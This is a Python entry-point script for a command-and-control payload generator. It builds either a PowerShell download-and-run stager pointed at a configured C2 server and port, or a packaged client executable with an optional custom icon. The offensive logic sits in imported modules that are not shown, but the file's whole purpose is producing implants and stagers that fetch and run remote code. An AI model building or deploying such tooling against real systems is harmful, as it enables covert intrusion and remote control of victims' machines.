#!/usr/bin/env python3
"""Payload generator entry point."""
import sys
import os
import argparse

sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))

from config import load_config
from c2.version import version_label
from payloads.generator import generate_payload, generate_ps_stager


def main(argv: list[str] | None = None):
    parser = argparse.ArgumentParser(description="Generate C2 payload")
    parser.add_argument("-c", "--config", default=None, help="Config file path")
    parser.add_argument(
        "-f", "--format", default=None, choices=["exe", "onefile", "onedir"],
        help="Output format (default: payload.output_format in the config, else exe)"
    )
    parser.add_argument("-o", "--output", default="c2_client", help="Output name")
    parser.add_argument("-i", "--icon", default=None, help="Icon file path")
    parser.add_argument(
        "--ps-stager", action="store_true", dest="ps_stager",
        help="Generate a PowerShell download-and-run stager instead of a compiled binary"
    )
    parser.add_argument(
        "--ps-shellcode", action="store_true", dest="ps_shellcode_deprecated",
        help="Deprecated alias for --ps-stager (this never generated shellcode)"
    )
    parser.add_argument("--version", action="version", version=version_label(),
                        help="print the c2-tool version and exit")
    args = parser.parse_args(argv)

    if args.ps_shellcode_deprecated and not args.ps_stager:
        print(
            "warning: --ps-shellcode is deprecated and never generated shellcode; "
            "it emits a download-and-run stager. Use --ps-stager.",
            file=sys.stderr,
        )

    cfg = load_config(args.config)

    if args.ps_stager or args.ps_shellcode_deprecated:
        out = generate_ps_stager(
            {"c2_server": cfg.network.c2_server, "port": cfg.network.port},
            output_file=f"{args.output}.ps1",
        )
        print(f"PowerShell stager written to {out}")
    else:
        client_script = os.path.join(
            os.path.dirname(os.path.abspath(__file__)), "run_client.py"
        )
        hidden = cfg.payload.get("hidden_imports", []) or []
        icon = args.icon or cfg.payload.get("icon")
        # `--format` wins when given; otherwise the config key is the default.
        # Use `is not None` rather than `or` so a falsy invalid value (false, 0,
        # "") is rejected instead of silently becoming exe.
        if args.format is not None:
            output_format = args.format
        else:
            configured = cfg.payload.get("output_format")
            output_format = "exe" if configured is None else configured
        if output_format not in ("exe", "onefile", "onedir"):
            parser.error(
                f"invalid payload.output_format {output_format!r} "
                "(choose exe, onefile, onedir)"
            )
        result = generate_payload(
            client_script=client_script,
            output_format=output_format,
            icon_path=icon,
            hidden_imports=hidden,
            output_name=args.output,
        )
        print(f"Payload generated: {result}")


if __name__ == "__main__":
    main()
